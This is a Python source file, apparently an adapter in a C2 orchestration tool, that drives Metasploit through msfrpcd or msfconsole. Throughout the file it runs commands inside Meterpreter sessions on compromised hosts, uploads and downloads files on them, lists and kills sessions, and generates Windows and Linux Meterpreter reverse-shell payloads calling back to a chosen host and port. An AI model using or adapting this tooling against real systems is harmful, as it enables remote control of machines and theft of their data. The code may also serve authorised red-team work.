import json
import os

from .base import Adapter, C2Error, check_single_line


class MetasploitAdapter(Adapter):
    """Metasploit Framework adapter.

    Supports both the msfrpcd JSON-RPC API and direct msfconsole resource-script
    execution. The default mode is "rpc" which talks to msfrpcd; set mode to
    "cli" to use msfconsole -r.

    Config keys:
        host          – msfrpcd host (default 127.0.0.1)
        port          – msfrpcd port (default 55553)
        username      – RPC username
        password / password_env – RPC password or env var
        ssl           – use SSL (default true)
        verify_tls    – verify cert (default true)
        mode          – "rpc" (default) or "cli"
        cli_bin       – path to msfconsole (cli mode)
        timeout_seconds – default 120
    """

    def __init__(self, name, cfg):
        super().__init__(name, cfg)
        self.rpc_host = self.cfg.get("host", "127.0.0.1")
        self.rpc_port = int(self.cfg.get("port", 55553))
        self.rpc_user = self.cfg.get("username", "msf")
        pw_env = self.cfg.get("password_env")
        self.rpc_pass = os.environ.get(pw_env, "") if pw_env else self.cfg.get("password", "")
        self.use_ssl = str(self.cfg.get("ssl", True)).lower() not in ("0", "false", "no")
        self.rpc_token = None
        self._mode = str(self.cfg.get("mode", "rpc")).lower()

    def _rpc_url(self):
        scheme = "https" if self.use_ssl else "http"
        return "%s://%s:%d/api/" % (scheme, self.rpc_host, self.rpc_port)

    def _rpc_call(self, method, *args):
        import urllib.request
        import urllib.error
        payload = json.dumps({"jsonrpc": "2.0", "method": method, "id": 1, "params": list(args)}).encode()
        headers = {"Content-Type": "application/json", "Accept": "application/json"}
        if self.rpc_token:
            headers["Authorization"] = "Bearer " + self.rpc_token
        req = urllib.request.Request(self._rpc_url(), data=payload, headers=headers, method="POST")
        ctx = None
        if str(self.cfg.get("verify_tls", True)).lower() in ("0", "false", "no"):
            import ssl
            ctx = ssl._create_unverified_context()
        try:
            with urllib.request.urlopen(req, timeout=self.timeout, context=ctx) as resp:
                raw = resp.read().decode("utf-8", "replace")
                return json.loads(raw) if raw.strip() else {}
        except urllib.error.HTTPError as ex:
            raise C2Error("msfrpc HTTP %s: %s" % (ex.code, ex.read().decode("utf-8", "replace")[:500]))
        except Exception as ex:
            raise C2Error("msfrpc: %s" % ex)

    def _auth(self):
        if self.rpc_token:
            return
        resp = self._rpc_call("auth.login", self.rpc_user, self.rpc_pass)
        token = resp.get("result", resp).get("token") if isinstance(resp.get("result", resp), dict) else None
        if not token:
            token = resp.get("token")
        if not token:
            raise C2Error("msfrpc auth.login failed: %s" % json.dumps(resp)[:200])
        self.rpc_token = token

    def _run_rc(self, commands):
        import tempfile
        cli = self.cfg.get("cli_bin", "msfconsole")
        fd, path = tempfile.mkstemp(prefix="msf-rc-", suffix=".rc", text=True)
        try:
            with os.fdopen(fd, "w") as f:
                f.write("\n".join(commands) + "\nexit\n")
            return self.run_cli([cli, "-q", "-r", path])
        finally:
            try:
                os.unlink(path)
            except OSError:
                pass

    def status(self):
        if self._mode == "cli":
            return self._run_rc(["version"])
        self._auth()
        return self._rpc_call("core.version")

    def sessions(self):
        if self._mode == "cli":
            return self._run_rc(["sessions -l"])
        self._auth()
        return self._rpc_call("session.list")

    def listeners(self):
        if self._mode == "cli":
            return self._run_rc(["jobs -l"])
        self._auth()
        return self._rpc_call("job.list")

    def execute(self, session, command):
        check_single_line("session", session)
        check_single_line("command", command)
        if not session or not command:
            raise C2Error("session and command are required")
        if self._mode == "cli":
            return self._run_rc(["sessions -i %s -c '%s'" % (session, command.replace("'", "'\"'\"'"))])
        self._auth()
        return self._rpc_call("session.meterpreter_run_single", session, command)

    def upload(self, session, local, remote):
        check_single_line("session", session)
        check_single_line("local", local)
        check_single_line("remote", remote)
        if self._mode == "cli":
            return self._run_rc(["sessions -i %s" % session, "upload %s %s" % (local, remote)])
        self._auth()
        return self._rpc_call("session.meterpreter_run_single", session, "upload %s %s" % (local, remote))

    def download(self, session, remote, local):
        check_single_line("session", session)
        check_single_line("remote", remote)
        check_single_line("local", local)
        if self._mode == "cli":
            return self._run_rc(["sessions -i %s" % session, "download %s %s" % (remote, local)])
        self._auth()
        return self._rpc_call("session.meterpreter_run_single", session, "download %s %s" % (remote, local))

    def generate(self, protocol="https", host="", port=443, os_name="linux", arch="x64", save="", fmt=""):
        for k, v in (("host", host), ("os", os_name), ("arch", arch)):
            check_single_line(k, v)
        if not host:
            raise C2Error("host is required")
        try:
            port = int(port)
        except Exception:
            raise C2Error("port must be an integer")
        payload_name = "windows/x64/meterpreter/reverse_%s" % protocol if "windows" in os_name.lower() else "linux/x64/meterpreter/reverse_%s" % protocol
        if fmt == "raw":
            fmt_flag = "raw"
        else:
            fmt_flag = fmt or "elf" if "linux" in os_name.lower() else fmt or "exe"
        commands = [
            "use payload/%s" % payload_name,
            "set LHOST %s" % host,
            "set LPORT %d" % port,
            "generate -f %s -o %s" % (fmt_flag, save or "/tmp/payload"),
        ]
        if self._mode == "cli":
            return self._run_rc(commands)
        self._auth()
        return self._rpc_call("module.execute", "payload", payload_name, {
            "LHOST": host, "LPORT": str(port), "FORMAT": fmt_flag,
        })

    def kill(self, session):
        check_single_line("session", session)
        if not session:
            raise C2Error("session is required")
        if self._mode == "cli":
            return self._run_rc(["sessions -k %s" % session])
        self._auth()
        return self._rpc_call("session.stop", session)
